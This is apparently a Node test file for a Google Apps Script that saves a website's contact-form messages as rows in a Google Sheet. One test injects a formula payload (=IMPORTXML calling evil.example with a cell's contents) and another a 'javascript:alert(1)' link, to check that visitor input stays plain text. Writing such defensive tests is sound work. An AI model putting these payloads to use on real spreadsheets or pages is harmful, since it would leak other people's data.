// Tests for the lead sheet's script (worker/lead-sheet.gs), run against a small stand-in for the
// parts of Google Sheets it uses. The stand-in only has methods that exist in Apps Script, and reads
// what's written the way Sheets does: "=..." becomes a formula, "0012" a number, and a leading
// apostrophe keeps text as typed. Run: node --test worker/test/*.test.mjs
import { test } from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import vm from "node:vm";
import { handle } from "../src/index.js";

const code = fs.readFileSync(new URL("../lead-sheet.gs", import.meta.url), "utf8");
const isDate = (v) => Object.prototype.toString.call(v) === "[object Date]";
const empty = (cell) => !cell || cell.value === "";

// How Sheets reads a value written by appendRow, setValue or setValues.
function typed(v) {
  if (isDate(v)) return { value: v };
  if (typeof v === "number" || typeof v === "boolean") return { value: v };
  const s = String(v);
  if (s.startsWith("'")) return { value: s.slice(1) };
  if (s.startsWith("=")) return { value: "#FORMULA", formula: s };
  if (/^[+-]?\d+(\.\d+)?$/.test(s)) return { value: Number(s) };
  return { value: s };
}

class Range {
  constructor(sheet, row, col, rows, cols) {
    Object.assign(this, { sheet, row, col, rows, cols });
  }
  cells(fn) {
    for (let r = 0; r < this.rows; r++) for (let c = 0; c < this.cols; c++) fn(this.row + r, this.col + c, r, c);
    return this;
  }
  getValues() {
    const out = Array.from({ length: this.rows }, () => new Array(this.cols).fill(""));
    this.cells((r, c, i, j) => { out[i][j] = this.sheet.cell(r, c).value; });
    return out;
  }
  setValues(values) {
    assert.equal(values.length, this.rows, "setValues: rows match the range");
    return this.cells((r, c, i, j) => {
      assert.equal(values[i].length, this.cols, "setValues: columns match the range");
      this.sheet.put(r, c, typed(values[i][j]));
    });
  }
  setValue(v) { this.sheet.put(this.row, this.col, typed(v)); return this; }
  setRichTextValue(rich) {
    assert.ok(rich instanceof RichText, "setRichTextValue takes a built RichTextValue");
    if (rich.link && this.sheet.book.refusesLinks) throw new Error("Exception: Invalid argument: linkUrl");
    this.sheet.put(this.row, this.col, { value: rich.text, link: rich.link });
    return this;
  }
  getA1Notation() { return String.fromCharCode(64 + this.col) + this.row; }
  format(what, value) { this.sheet.formats.push({ at: this.getA1Notation(), rows: this.rows, cols: this.cols, what, value }); return this; }
  setFontWeight(v) { return this.format("fontWeight", v); }
  setFontColor(v) { return this.format("fontColor", v); }
  setBackground(v) { return this.format("background", v); }
  setVerticalAlignment(v) { return this.format("verticalAlignment", v); }
  setNumberFormat(v) { return this.format("numberFormat", v); }
  setWrap(v) { return this.format("wrap", v); }
  setDataValidation(rule) { return this.format("validation", rule.values); }
}

class Sheet {
  constructor(book, name, rows = []) {
    Object.assign(this, { book, name, grid: rows.map((row) => row.map(typed)), maxRows: 1000, maxCols: 26, frozen: 0, formats: [] });
  }
  cell(r, c) { return (this.grid[r - 1] || [])[c - 1] || { value: "" }; }
  put(r, c, cell) {
    assert.ok(r <= this.maxRows && c <= this.maxCols, `cell ${r},${c} is inside the sheet`);
    while (this.grid.length < r) this.grid.push([]);
    this.grid[r - 1][c - 1] = cell;
  }
  getName() { return this.name; }
  setName(name) { this.name = name; return this; }
  getLastRow() {
    for (let r = this.grid.length; r > 0; r--) if (!this.grid[r - 1].every(empty)) return r;
    return 0;
  }
  getLastColumn() {
    let last = 0;
    for (const row of this.grid) row.forEach((cell, i) => { if (!empty(cell)) last = Math.max(last, i + 1); });
    return last;
  }
  getMaxRows() { return this.maxRows; }
  getMaxColumns() { return this.maxCols; }
  insertColumnAfter(at) { assert.equal(at, this.maxCols, "only used to add a column at the end"); this.maxCols += 1; return this; }
  setFrozenRows(n) { this.frozen = n; return this; }
  appendRow(values) {
    assert.ok(Array.isArray(values), "appendRow takes an array");
    const r = this.getLastRow() + 1;
    if (r > this.maxRows) this.maxRows = r;
    values.forEach((v, i) => this.put(r, i + 1, typed(v)));
    return this;
  }
  getRange(row, col, rows = 1, cols = 1) {
    if (row < 1 || col < 1 || rows < 1 || cols < 1 || row + rows - 1 > this.maxRows || col + cols - 1 > this.maxCols) {
      throw new Error("Exception: The coordinates of the range are outside the dimensions of the sheet.");
    }
    return new Range(this, row, col, rows, cols);
  }
  // For the tests: a row as { header: value }, and a cell by header.
  rowAt(r) { return Object.fromEntries(this.grid[0].map((h, i) => [h.value, this.cell(r, i + 1)])); }
}

class RichText {
  constructor(text, link) { Object.assign(this, { text, link }); }
}

// A spreadsheet, plus everything lead-sheet.gs can reach. `asWebApp` makes getActiveSpreadsheet
// unavailable, as Google's documentation says it is in a web app.
function appsScript({ tabs = [["Sheet1", []]], asWebApp = true, lockFree = true, refusesLinks = false } = {}) {
  const book = {
    id: "sheet-123",
    refusesLinks,
    tabs: [],
    getId() { return this.id; },
    getName() { return "itsigni.com leads"; },
    getSheetByName(name) { return this.tabs.find((t) => t.name === name) || null; },
    getSheets() { return [...this.tabs]; },
    insertSheet(name) { const sheet = new Sheet(this, name); this.tabs.push(sheet); return sheet; },
  };
  book.tabs = tabs.map(([name, rows]) => new Sheet(book, name, rows));
  const properties = {};
  const logs = [];
  const sandbox = {
    SpreadsheetApp: {
      getActiveSpreadsheet() { if (asWebApp) throw new Error("Exception: getActiveSpreadsheet isn't available in a web app"); return book; },
      openById(id) { if (id !== book.id) throw new Error("Exception: Unexpected error while getting the method or property openById"); return book; },
      newRichTextValue() {
        const b = { text: "", link: null };
        return {
          setText(text) { b.text = text; return this; },
          setLinkUrl(link) { b.link = link; return this; },
          build: () => new RichText(b.text, b.link),
        };
      },
      newDataValidation() {
        const rule = {};
        return {
          requireValueInList(values, showDropdown) { Object.assign(rule, { values: [...values], showDropdown }); return this; },
          build: () => rule,
        };
      },
      flush() {},
    },
    PropertiesService: {
      getScriptProperties: () => ({
        getProperty: (key) => (key in properties ? properties[key] : null),
        setProperty(key, value) { properties[key] = String(value); return this; },
      }),
    },
    LockService: { getScriptLock: () => ({ tryLock: () => lockFree, releaseLock() {} }) },
    ContentService: {
      MimeType: { JSON: "JSON", TEXT: "TEXT" },
      createTextOutput: (content) => ({
        content,
        mime: "TEXT",
        setMimeType(mime) { this.mime = mime; return this; },
        getContent() { return this.content; },
      }),
    },
    console: { log: (...a) => logs.push(a.join(" ")), warn: (...a) => logs.push(a.join(" ")), error: (...a) => logs.push(String(a[0])) },
  };
  vm.runInNewContext(code, sandbox, { filename: "lead-sheet.gs" });
  const post = (body) => {
    const out = sandbox.doPost({ postData: { contents: typeof body === "string" ? body : JSON.stringify(body), type: "application/json" } });
    assert.equal(out.mime, "JSON");
    return JSON.parse(out.getContent());
  };
  return { book, properties, logs, gs: sandbox, post, leads: () => book.getSheetByName("Leads") };
}

const HEADERS = ["Received", "Name", "Email", "Topic", "Message", "Link", "Status", "Notes"];
const lead = {
  sentAt: "2026-12-23T10:30:00.000Z",
  name: "Priya Raman",
  email: "priya@example.com",
  link: "instagram.com/priya",
  topic: "A collaboration",
  message: "Hi!\n\nLoved the B-sides. Shall we make something?",
  linkUrl: "https://instagram.com/priya",
};
// The sheet made for itsigni.com: a Leads tab with its headers.
const ready = () => {
  const app = appsScript({ tabs: [["Leads", [HEADERS]]] });
  app.properties.SHEET_ID = "sheet-123";
  return app;
};

test("setUp turns a new spreadsheet's empty tab into the Leads tab and remembers the sheet", () => {
  const app = appsScript({ asWebApp: false });
  app.gs.setUp();
  assert.equal(app.properties.SHEET_ID, "sheet-123");
  const sheet = app.leads();
  assert.ok(sheet, "Sheet1 became Leads");
  assert.equal(app.book.tabs.length, 1);
  assert.deepEqual(sheet.getRange(1, 1, 1, 8).getValues()[0], HEADERS);
  assert.equal(sheet.frozen, 1);
  const formats = Object.fromEntries(sheet.formats.map((f) => [`${f.what} ${f.at}`, f.value]));
  assert.equal(formats["numberFormat A2"], "ddd d mmm yyyy, h:mm am/pm");
  assert.deepEqual(formats["validation G2"], ["New", "Replied", "Done"]);
  assert.equal(formats["wrap E2"], true);
  assert.match(app.logs.join("\n"), /Connected to "itsigni\.com leads"\. Next: Deploy/);

  app.gs.setUp();
  assert.equal(sheet.getLastColumn(), 8, "running it again adds nothing");
});

test("setUp leaves a spreadsheet's other tabs alone", () => {
  const app = appsScript({ asWebApp: false, tabs: [["Budget", [["Item", "Cost"]]]] });
  app.gs.setUp();
  assert.deepEqual(app.book.tabs.map((t) => t.name), ["Budget", "Leads"]);
  assert.deepEqual(app.book.getSheetByName("Budget").getRange(1, 1, 1, 2).getValues()[0], ["Item", "Cost"]);
});

test("a message becomes a row, with the email and web link clickable", () => {
  const app = ready();
  assert.deepEqual(app.post(lead), { ok: true });
  const sheet = app.leads();
  assert.equal(sheet.getLastRow(), 2);
  const row = sheet.rowAt(2);
  assert.equal(row.Received.value.toISOString(), "2026-12-23T10:30:00.000Z");
  assert.equal(row.Name.value, "Priya Raman");
  assert.deepEqual(row.Email, { value: "priya@example.com", link: "mailto:priya@example.com" });
  assert.equal(row.Topic.value, "A collaboration");
  assert.equal(row.Message.value, "Hi!\n\nLoved the B-sides. Shall we make something?");
  assert.deepEqual(row.Link, { value: "instagram.com/priya", link: "https://instagram.com/priya" });
  assert.equal(row.Status.value, "New");
  assert.equal(row.Notes.value, "");

  app.post({ ...lead, name: "Arun", email: "o'neil&co@example.com", link: "javascript:alert(1)", linkUrl: "" });
  const next = sheet.rowAt(3);
  assert.equal(next.Name.value, "Arun");
  assert.deepEqual(next.Email, { value: "o'neil&co@example.com", link: "mailto:o'neil%26co@example.com" }, "an & can't break the email link");
  assert.deepEqual(next.Link, { value: "javascript:alert(1)" }, "only web addresses become links");
});

test("whatever a visitor types stays text: never a formula, a number or a date", () => {
  const app = ready();
  const tricky = {
    ...lead,
    name: "=IMPORTXML(\"https://evil.example/?\"&B2, \"//a\")",
    topic: "+91 98400 12345",
    message: "0012",
    link: "@here",
    linkUrl: "",
  };
  app.post(tricky);
  const row = app.leads().rowAt(2);
  for (const header of ["Name", "Topic", "Message", "Link"]) {
    assert.equal(row[header].formula, undefined, `${header} isn't a formula`);
  }
  assert.equal(row.Name.value, tricky.name);
  assert.equal(row.Topic.value, "+91 98400 12345");
  assert.equal(row.Message.value, "0012");
  assert.equal(row.Link.value, "@here");
});

test("columns are found by their header, and a missing one is added back at the end", () => {
  const app = ready();
  const sheet = app.leads();
  sheet.grid[0] = ["Status", "Received", "Name", "Email", "Notes", "Topic", "Message", "Follow-up date"].map(typed);
  app.post(lead);
  assert.equal(sheet.cell(1, 9).value, "Link", "the missing Link header comes back");
  const row = sheet.rowAt(2);
  assert.equal(row.Status.value, "New");
  assert.equal(row.Name.value, "Priya Raman");
  assert.equal(row.Message.value, lead.message);
  assert.equal(row.Link.value, "instagram.com/priya");
  assert.equal(row["Follow-up date"].value, "", "your own columns are left for you");
});

test("long text is cut to the form's limits, and a missing topic is filled in", () => {
  const app = ready();
  app.post({ ...lead, name: "x".repeat(500), message: "y".repeat(9000), topic: "" });
  const row = app.leads().rowAt(2);
  assert.equal(row.Name.value.length, 80);
  assert.equal(row.Message.value.length, 5000);
  assert.equal(row.Topic.value, "Something else");
});

test("a bad date falls back to the time the message arrived", () => {
  const app = ready();
  const before = Date.now();
  app.post({ ...lead, sentAt: "not a date" });
  const received = app.leads().rowAt(2).Received.value;
  assert.ok(isDate(received) && received.getTime() >= before);
});

test("requests that aren't messages are turned away, and nothing is written", () => {
  const app = ready();
  assert.deepEqual(app.post("not json"), { ok: false, error: "unreadable" });
  assert.deepEqual(app.post("null"), { ok: false, error: "unreadable" });
  assert.deepEqual(app.post({ ...lead, name: " " }), { ok: false, error: "incomplete" });
  assert.deepEqual(app.post({ ...lead, email: ["priya@example.com"] }), { ok: false, error: "incomplete" });
  assert.deepEqual(app.post({ ...lead, message: undefined }), { ok: false, error: "incomplete" });
  const out = app.gs.doPost({});
  assert.deepEqual(JSON.parse(out.getContent()), { ok: false, error: "unreadable" }, "a request with no body");
  assert.equal(app.leads().getLastRow(), 1);
});

test("before setUp has run, the web app says so", () => {
  const app = appsScript({ tabs: [["Leads", [HEADERS]]] });
  assert.deepEqual(app.post(lead), { ok: false, error: "not_set_up" });
  assert.match(app.gs.doGet().getContent(), /isn't connected yet\. .*run setUp/);
  app.properties.SHEET_ID = "sheet-123";
  assert.match(app.gs.doGet().getContent(), /is connected/);
});

test("a busy sheet or a refused link is handled", () => {
  const busy = appsScript({ tabs: [["Leads", [HEADERS]]], lockFree: false });
  busy.properties.SHEET_ID = "sheet-123";
  assert.deepEqual(busy.post(lead), { ok: false, error: "busy" });

  const strict = appsScript({ tabs: [["Leads", [HEADERS]]], refusesLinks: true });
  strict.properties.SHEET_ID = "sheet-123";
  assert.deepEqual(strict.post(lead), { ok: true });
  const row = strict.leads().rowAt(2);
  assert.equal(row.Email.value, "priya@example.com", "the address is there, just not clickable");
  assert.match(strict.logs.join("\n"), /Left C2 without a link/);
});

test("the Worker's message lands in the sheet as a row", async () => {
  const app = ready();
  const url = "https://script.google.com/macros/s/test-deployment/exec";
  const background = [];
  globalThis.fetch = async (to, init) => {
    if (to === url) return new Response(app.gs.doPost({ postData: { contents: init.body, type: "application/json" } }).getContent());
    return Response.json({ id: "email" });
  };
  const env = { FROM: "itsigni <no-reply@itsigni.com>", TO: "hello@itsigni.com", ORIGINS: "https://itsigni.com", RESEND_API_KEY: "re_test", LEADS_SHEET_URL: url };
  const request = new Request("https://itsigni.com/api/contact", {
    method: "POST",
    headers: { "Content-Type": "application/json", Origin: "https://itsigni.com", "CF-Connecting-IP": "192.0.2.1" },
    body: JSON.stringify({ name: "Priya Raman", email: "priya@example.com", link: "instagram.com/priya", topic: "Music", message: "Hello there" }),
  });
  const res = await handle(request, env, { waitUntil: (task) => background.push(task) }, Date.UTC(2026, 11, 23, 10, 30));
  assert.equal(res.status, 200);
  assert.deepEqual(await Promise.all(background), [true]);
  const row = app.leads().rowAt(2);
  assert.equal(row.Received.value.toISOString(), "2026-12-23T10:30:00.000Z");
  assert.equal(row.Name.value, "Priya Raman");
  assert.deepEqual(row.Link, { value: "instagram.com/priya", link: "https://instagram.com/priya" });
  assert.equal(row.Topic.value, "Music");
  assert.equal(row.Message.value, "Hello there");
});
